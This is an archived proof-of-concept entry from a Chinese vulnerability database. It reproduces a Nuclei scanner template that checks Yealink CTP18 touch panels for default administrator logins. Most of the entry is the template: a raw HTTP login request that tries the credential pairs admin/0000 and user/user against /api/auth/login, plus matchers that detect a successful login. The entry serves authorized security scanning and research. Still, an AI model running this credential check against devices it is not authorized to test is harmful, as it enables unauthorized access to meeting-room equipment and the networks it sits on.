---
title: 'yealink-default-login: Yealink CTP18 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Yealink CTP18
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/yealink/yealink-default-login.yaml
biupoc_url: https://poc.biu.life/ti/zIYAypMS1q-NE_-mBWxAe6lPmBtcK_ddYZ6QVwpIHa1x9FzgUc1xhQCX-5-Xc9roiODmzzXxZvJNsYQ6vFUT108
references:
- https://s4e.io/tools/yealink-ctp18-default-login-scanner
- https://support.yealink.com/document-detail/8d786a40fc414b8ea067c3d36c477eb7
- https://sistek.cl/wp-content/uploads/2024/12/ctp18-touch-panel-manual.pdf
- https://www.yealink.com/en/onepage/yealink-default-password
- https://support.yealink.com/en/portal/knowledge/show?id=6459d5410a11b818a75425ce
- https://www.reddit.com/r/MicrosoftTeams/comments/1je38je/teams_room_pro_yealink_a30a40_device_passwords/
- https://support.yealink.com/document-detail/769e8d4abad64b9fae481e9ad9506044
---

# yealink-default-login: Yealink CTP18 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zIYAypMS1q-NE_-mBWxAe6lPmBtcK_ddYZ6QVwpIHa1x9FzgUc1xhQCX-5-Xc9roiODmzzXxZvJNsYQ6vFUT108) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yealink CTP18
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yealink CTP18 Default Administrator Credentials Discovered.

## PoC

```yaml
id: yealink-default-login

info:
  name: Yealink CTP18 - Default Login
  author: parzival,arbenn@pretera.com
  severity: high
  description: |
    Yealink CTP18 Default Administrator Credentials Discovered.
  reference:
    - https://support.yealink.com
  metadata:
    verified: true
    max-request: 1
    fofa-query: Yealink CTP18
  tags: default-login,yealink,vuln

http:
  - raw:
      - |
        POST /api/auth/login?p=Login&t=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Accept: application/json, text/plain, */*

        username={{username}}&pwd={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
        - user
      password:
        - '0000'
        - user

    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"ret":"ok","data":true}'
          - '{"ret":"ok","data":"ok"}'
        condition: or

      - type: word
        part: content_type
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a004630440220318d054afb3340844a5206a9372fc759e7405e4518f7c0d2f1c95f36e35ed350022035953a9a4171eff1f8a2afc1b5e9b61ea384c3609eb0f95a6038ae8020ce430e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yealink-default-login-yealink-ctp18-default-login.yaml`](../../pocs/2025/2025_yealink-default-login-yealink-ctp18-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/yealink/yealink-default-login.yaml
- https://s4e.io/tools/yealink-ctp18-default-login-scanner
- https://support.yealink.com/document-detail/8d786a40fc414b8ea067c3d36c477eb7
- https://sistek.cl/wp-content/uploads/2024/12/ctp18-touch-panel-manual.pdf
- https://www.yealink.com/en/onepage/yealink-default-password
- https://support.yealink.com/en/portal/knowledge/show?id=6459d5410a11b818a75425ce
- https://www.reddit.com/r/MicrosoftTeams/comments/1je38je/teams_room_pro_yealink_a30a40_device_passwords/
- https://support.yealink.com/document-detail/769e8d4abad64b9fae481e9ad9506044
